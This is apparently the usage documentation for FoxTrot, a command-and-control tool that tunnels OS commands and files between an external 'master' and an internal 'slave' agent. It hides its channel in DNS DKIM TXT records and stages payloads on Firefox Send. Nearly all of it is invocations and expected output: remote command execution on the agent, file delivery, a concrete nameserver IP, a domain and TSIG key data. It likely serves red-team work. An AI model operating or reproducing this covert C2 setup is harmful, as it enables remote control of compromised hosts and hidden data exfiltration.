## Terms:

```
FFSend - Mozilla Firefox Send Service
DNS -  Domain Name System
TSIG - Transaction Signature
TXT - Text Record
DKIM -  DomainKeys Identified Mail
IC - Interactive console
```

## Agent Commands:
Most commands are usable from the interactive FoxTrot console as well as from the command line or scheduled in cron (batch). Whenever the usage differs such invocations are marked appropriately.

### `show`

- Shows DNS TXT DKIM record with commands from agents in DNS broker service. 
- Invocation: interactive console, batch
- Role: Master, Slave

*Expected output:*

```
v=DKIM1; h=sha256; k=rsa; t=y; s=email; p=nCohnr6A1i0I7SOAMCs7tKfYxaTeWrT3aekzIDCBxNVb60vF9r2CpC-f8rXZGKge1lWuBmqdytAl-ZzLjLGKOnWPyMk8YmlEJqw8zZEEjsA15QIMGtLkecMA6W6_zt4kIt43qCWfeX1ja40I_1kfkgsimFcqwY9o6xDsxd9P_wGHv6hn
```

### `ident`
- Shows agent self identification parameters in DNS broker service. 
- Invocation: interactive console, batch
- Role: Master, Slave

*Expected output:*

```
Agent: ID:agent_195694e2 >> RR:352d079ffdaddd23edd407ff32a66c48._domainkey.s3bucket.stream @138.68.234.147
```

_Note: `agent_195694e2` is the identification of a channel in the DNS broker master and server can communicate through_

### `peek`
- Shows unwrapped and unencrypted protocol parameters in agent's channel in DNS broker service. 
- Invocation: interactive console, batch
- Role: Master, Slave 

*Expected output*:

In case there is command queued up on the agent channel:

```
{"t":"s","s":"W","u":"https://send.firefox.com/download/d848ef7a2d/#BhHiA6cql71ntBwf6-RFLg","c":"o"}
```

~or~

In case of no instruction queued up on the agent channel

```
{"u":"","t":"s","s":"W","c":""}
```

### `reset`

- Resets data in DNS TXT DKIM record, blanks out protocol placeholders.
- Invocation: interactive console, batch
- Role: Master, Slave 

*Expected output*:

Before reset:

```
{"t":"s","s":"W","u":"https://send.firefox.com/download/d848ef7a2d/#BhHiA6cql71ntBwf6-RFLg","c":"o"}
```

After reset:

```
{"u":"","t":"s","s":"W","c":""}
```

### `recv`
- Polls DNS agent channel command record for instructions, interacts with FFSend data repository for retrieval of stored data, and unwrapping it locally on the agent, updates DNS record with state of the agent channel

- Invocation: interactive console, batch

    _Note: interactive console has additional feature of threading the poll every x seconds.
    Batch is a one time receive._
    Interactive console can issue `recv poll` to poll for x seconds available and set by `set` interactive command. 
- Role: Master, Slave 


IC: `recv`
One time fetch
*Expected Output*

```
<Execution of receive ...>
```

~ or ~

Absence of tasks on the agent channel:

```
08/07/2018 06:31:00 PM UTC - INFO - No Job posted for agent
```

Starting background `recv` thread watchdog:

IC: `recv poll`

*Expected Output*

```
08/07/2018 06:44:06 PM UTC - INFO - Request to start recv thread
```

~ or ~ when the thread is already running:

```
Recv polling already running
08/07/2018 06:52:41 PM UTC - WARNING - Recv polling already running(140679882700544)
```

Note: `recv poll` attribute is modifiable by a `set ` command. An example of polling counter set to 6 seconds is: `set recv_watch=6`

### `set`
- Sets and lists agent parameters in the IC. 
- Invocation: interactive console
- Role: Master, Slave 

`set`

*Expected output*

```
recv_watch : 6
ttl : 60
nssrv : 138.68.234.147
tsigname : test
tsigrdata : RMBQzTi1OcHY==
agent : b'agent_195694e2'
args : Namespace(action='console', agent='agent_195694e2', domain='s3bucket.stream', ffservice='https://send.firefox.com/', nserver='138.68.234.147', role='slave', tsigname='test', tsigrdata=<_io.TextIOWrapper name='config/tsig-test.dat' mode='r' encoding='UTF-8'>, verbose='info')
domain : s3bucket.stream
tsig : {'test': 'RMBQzTi1OeA=='}
verbose : info
service : https://send.firefox.com/
key : 352d079ffdaddd23edd407ff32a66c48
role : slave
```

`set recv_watch=6`

*Expected output*
```
recv_watch : 6
```

### `clear`
- Clears the screen
- Invocation: interactive console
- Role: Master, Slave 

### `csend`
- sends command for execution on the the agent channel.
- Invocation: interactive console, batch
- Role: Master, Slave 

*Expected output*

Master:

```
Encrypting data from "tmpk303wfk8"
100%|█████████████████████████████████████████████████████████| 5.00/5.00 [00:00<00:00, 27.7KB/s]
Uploading "tmpk303wfk8"
100%|███████████████████████████████████████████████████████████| 201/201 [00:00<00:00, 1.02KB/s]
```

Slave (with `recv` or `recv poll` on)

```
== Incoming request ==
Checking if file exists...
Fetching metadata...
The file wishes to be called 'tmpk303wfk8' and is 5 bytes in size
Downloading https://send.firefox.com/download/eb232656c4/#E-wZMYm2frtutJGioGJIdw
100%|██████████| 21.0/21.0 [00:00<00:00, 17.0KB/s]
08/07/2018 07:21:52 PM UTC - INFO -
==> Request: (ls -l) <==
Decrypting to temp file
100%|██████████| 5.00/5.00 [00:00<00:00, 7.77KB/s]
Suggested name:  tmpk303wfk8
<== Response posted ==>

Encrypting data from "tmp4cq724ta"
100%|██████████| 557/557 [00:00<00:00, 1.97MB/s]
Uploading "tmp4cq724ta"
```

### `dsend`

- Sends data file through the agent channel. 
- Invocation: interactive console, batch
- Role: Master, Slave 

*Example output*

Master:

```
Encrypting data from "os.cmd"
100%|█████████████████████████████████████████████████████████| 9.00/9.00 [00:00<00:00, 53.2KB/s]
Uploading "os.cmd"
100%|███████████████████████████████████████████████████████████| 205/205 [00:00<00:00, 1.22KB/s]
```

Slave (with `recv` or `recv poll` on)

```
== Incoming request ==
Checking if file exists...
Fetching metadata...
The file wishes to be called 'os.cmd' and is 9 bytes in size
Downloading https://send.firefox.com/download/45a2cb6ddd/#_Nl-j0FytFT6jnZ9t_bROA
100%|██████████| 25.0/25.0 [00:00<00:00, 7.27KB/s]
Decrypting to temp file
100%|██████████| 9.00/9.00 [00:00<00:00, 17.0KB/s]
Suggested name:  os.cmd
```

## Sample Workflow and Test Cases

### Interactive Console invoked as:
``` 
./foxtrot.py --agent agent_195694e2 --tsigname test --tsigrdata config/tsig-test.dat --nserver 138.68.234.147 --domain s3bucket.stream --role master --verbose info console
```


Roles:

`Red - Master, Blue - Slave`

### Case 1: _Red_ sends command for execution on _Blue_


- Master sends OS command:

    `csend ls -l`

Expected output:
```
Encrypting data from "tmpcl1gzyjn"
100%|██████████████████████████████████████████████████| 5.00/5.00 [00:00<00:00, 28.1KB/s]
Uploading "tmpcl1gzyjn"
100%|██████████████████████████████████████████████████████| 201/201 [00:00<00:00, 463B/s]
```
- Slave issues one-time interactive receive:

    ` recv `

Expected output:
```
Checking if file exists...
Fetching metadata...
The file wishes to be called 'tmpcl1gzyjn' and is 5 bytes in size
Downloading https://send.firefox.com/download/cce72d4628/#uhcxfjCGwFKwykbcA744BA
100%|██████████████████████████████████████████████████| 21.0/21.0 [00:00<00:00, 16.7KB/s]
Decrypting to temp file
100%|██████████████████████████████████████████████████| 5.00/5.00 [00:00<00:00, 9.11KB/s]
Suggested name:  tmpcl1gzyjn
08/07/2018 06:15:50 PM UTC - INFO -
==> Request: (ls -l) <==
<== Response posted ==>

Encrypting data from "tmp_ef3g5yv"
100%|████████████████████████████████████████████████████| 557/557 [00:00<00:00, 2.17MB/s]
Uploading "tmp_ef3g5yv"
100%|████████████████████████████████████████████████████| 753/753 [00:00<00:00, 4.58KB/s]
```
    -or-
- Slave launches a background thread to poll data repository for incoming commands, and acts accordingly:

    ` recv poll`

### Case 2: _Red_ sends a file to _Blue_
(This file could be data or script used by a  operator interactively)

- Master sends OS command:

    `dsend /tmp/os.cmd`

Expected output:
```
Encrypting data from "os.cmd"
100%|██████████████████████████████████████████████████| 9.00/9.00 [00:00<00:00, 42.6KB/s]
Uploading "os.cmd"
100%|██████████████████████████████████████████████████████| 205/205 [00:00<00:00, 513B/s]
```
- Slave issues one-time interactive receive:

    ` recv `

Expected output:
```
Checking if file exists...
Fetching metadata...
The file wishes to be called 'os.cmd' and is 9 bytes in size
Downloading https://send.firefox.com/download/40a55eeb81/#Ia_n7qrXhUVdgNQezEL-yA
100%|██████████████████████████████████████████████████| 25.0/25.0 [00:00<00:00, 20.8KB/s]
Decrypting to temp file
100%|██████████████████████████████████████████████████| 9.00/9.00 [00:00<00:00, 15.3KB/s]
Suggested name:  os.cmd
```
~ or ~

- Slave launches a background thread to poll data repository for incoming commands, and acts accordingly:

    ` recv poll`

## FoxTrot command protocol

Every message on the agent channel is encrypted in the DKIM DNS TXT record. The message adheres to the following simple JSON protocol. 

```
{
	msgtype(t): request(q) | response(s)
    jobstate(s): AWAIT(W)|ABUSY(B)|SJOB(J)
            Agent sets the following states:
			   (response from agent) AWAIT: Agent is idle waiting for instructions
			   (response from agent) ABUSY: Agent has picked up job and executing

		   	Server sets the following states:
			   (request from server) SJOB: Server posted new job to the Agent. Agent needs to pick it up upon next checkin

	req_type(c): oscmd(o)|file(f)|mcmd(m)
			 oscmd: Agent is tasked with executing an os command, inline or path to file with commands (not script).
			 file: Agent is tasked with saving data to disk in a file
			 mcmd: Agent is tasked to execute it's maintenance (not implemented)

	resp_type: url

	 url(u): Server is to pick up response from agent at this sendservice URL
	 url(u):  Agent is to pick up data for request types from this sendservice URL

	timestamp: date/time UTC epoch (not implemented)
}


Sample Request by server to agent to execute OS command, details at the url ...
{
 't':'q',
 's':'J',
 'c' :'o',
 'u': 'http://....FFSend.......................'
}

{ 't':'q', 's':'J', 'c' :'o' 'u': 'http://.........FFSend..................' }
```

## General help

```
usage: foxtrot.py [--help] --agent [AGENT] --tsigname [TSIGNAME] --tsigrdata
                  [TSIGRDATA] --nserver [NSERVER] --domain [DOMAIN]
                  [--ffservice FFSERVICE] [--verbose {info,debug}] --role
                  {master,slave}
                  <action: send|recv|console|agent> [action options] ...

                
                C&C Infrastructure to deliver files and shuttle command execution instructions 
					 between an external actor and an internal agent, over Firefox Send service,  
                with a command channel over DNS.

                More information https://github.com/dsnezhkov/foxtrot/wiki 
                

positional arguments:
  <action: send|recv|console|agent> [action options]
                        Valid actions: send|recv

optional arguments:
  --help                Foxtrot Help
  --ffservice FFSERVICE
  --verbose {info,debug}
                        Verbosity level. Default: info
  --role {master,slave}
                        Role of the agent.

Required parameters:
  --agent [AGENT]       Agent id
  --tsigname [TSIGNAME]
                        TSIG name and Key
  --tsigrdata [TSIGRDATA]
                        TSIG data file
  --nserver [NSERVER]   Name Server IP
  --domain [DOMAIN]     Domain

<ACTION:  'send'>
usage: foxtrot.py send [-h] --operation {dfile,ocmd,mcmd} [--dfpath [DFPATH]]
                       [--ocmd OCMD] [--ofpath [OFPATH]] [--mcmd MCMD]

optional arguments:
  -h, --help            show this help message and exit
  --operation {dfile,ocmd,mcmd}
                        dfile: send data file for download as data; ocmd: send
                        command instruction for execution be agent, mcmd: send
                        internal command instruction for agent
  --dfpath [DFPATH]     dfpath: Path to readable data file
  --ocmd OCMD           OS command to send
  --ofpath [OFPATH]     ofpath: Path to readable os commands file
  --mcmd MCMD           Internal command to send


<ACTION:  'recv'>
usage: foxtrot.py recv [-h]

optional arguments:
  -h, --help  show this help message and exit


<ACTION:  'console'>
usage: foxtrot.py console [-h]

optional arguments:
  -h, --help  show this help message and exit


<ACTION:  'agent'>
usage: foxtrot.py agent [-h] --operation
                        {generate,delete,reset,ident,show,peek,post}
                        [--interval_low [INTERVAL_LOW]]
                        [--interval_high [INTERVAL_HIGH]]

optional arguments:
  -h, --help            show this help message and exit
  --operation {generate,delete,reset,ident,show,peek,post}
                        generate: generate agent record entry; delete: delete
                        agent record entry; reset: reset agent record entry to
                        defaults; show: show DNS record; peek: peek at job
                        data in the DNS record; post: post request for agent,
                        post response from the agent; ident: identify agent
                        record
  --interval_low [INTERVAL_LOW]
                        Check DNS record every (#)seconds (lower), set to 0 if
                        only once
  --interval_high [INTERVAL_HIGH]
                        Check DNS record every (#)seconds (high), set to 0 if
                        only once
```

## Examples of console
![Console](https://github.com/dsnezhkov/foxtrot/blob/master/docs/console.png)


## Examples of command line operation

```bash
============= Sending Data File==============
Master: Sending data file
foxtrot.py --agent agent_195694e2 --tsigname test2 --tsigrdata config/tsig-test2.dat --nserver 138.68.234.147 --domain s3bucket.stream --role master --verbose info send --operation dfile --dfpath /tmp/datafile2
Slave: Processing request
foxtrot.py --agent agent_195694e2 --tsigname test2 --tsigrdata config/tsig-test2.dat --nserver 138.68.234.147 --domain s3bucket.stream --role slave --verbose info recv
============= Sending OS Execution (file) ==============
Master: Posting os exec() instructions
>>>
test
<<<
foxtrot.py --agent agent_195694e2 --tsigname test2 --tsigrdata config/tsig-test2.dat --nserver 138.68.234.147 --domain s3bucket.stream --role master --verbose info send --operation ocmd --ofpath /tmp/os.cmd2
Slave: Processing request
foxtrot.py --agent agent_195694e2 --tsigname test2 --tsigrdata config/tsig-test2.dat --nserver 138.68.234.147 --domain s3bucket.stream --role slave --verbose info recv
Master: Processing response
foxtrot.py --agent agent_195694e2 --tsigname test2 --tsigrdata config/tsig-test2.dat --nserver 138.68.234.147 --domain s3bucket.stream --role master --verbose info recv
============= Sending OS Execution (command line) ==============
Master: Posting os exec() instructions
foxtrot.py --agent agent_195694e2 --tsigname test2 --tsigrdata config/tsig-test2.dat --nserver 138.68.234.147 --domain s3bucket.stream --role master --verbose info send --operation ocmd --ocmd ps -ef | grep bash
Slave: Showing raw record
foxtrot.py --agent agent_195694e2 --tsigname test2 --tsigrdata config/tsig-test2.dat --nserver 138.68.234.147 --domain s3bucket.stream --role slave --verbose info agent --operation show
Slave: Peeking at request
foxtrot.py --agent agent_195694e2 --tsigname test2 --tsigrdata config/tsig-test2.dat --nserver 138.68.234.147 --domain s3bucket.stream --role slave --verbose info agent --operation peek
Slave: Processing request
foxtrot.py --agent agent_195694e2 --tsigname test2 --tsigrdata config/tsig-test2.dat --nserver 138.68.234.147 --domain s3bucket.stream --role slave --verbose info recv
Master: Processing response
foxtrot.py --agent agent_195694e2 --tsigname test2 --tsigrdata config/tsig-test2.dat --nserver 138.68.234.147 --domain s3bucket.stream --role master --verbose info recv
Master: Peeking at response
foxtrot.py --agent agent_195694e2 --tsigname test2 --tsigrdata config/tsig-test2.dat --nserver 138.68.234.147 --domain s3bucket.stream --role slave --verbose info agent --operation peek
============= Misc ==============
Master: Resetting agent's instructions
foxtrot.py --agent agent_195694e2 --tsigname test2 --tsigrdata config/tsig-test2.dat --nserver 138.68.234.147 --domain s3bucket.stream --role master --verbose info agent --operation reset
Slave: Resetting agent's instructions
foxtrot.py --agent agent_195694e2 --tsigname test2 --tsigrdata config/tsig-test2.dat --nserver 138.68.234.147 --domain s3bucket.stream --role master --verbose info agent --operation reset
Slave: Identifying myself
foxtrot.py --agent agent_195694e2 --tsigname test2 --tsigrdata config/tsig-test2.dat --nserver 138.68.234.147 --domain s3bucket.stream --role master --verbose info agent --operation ident

```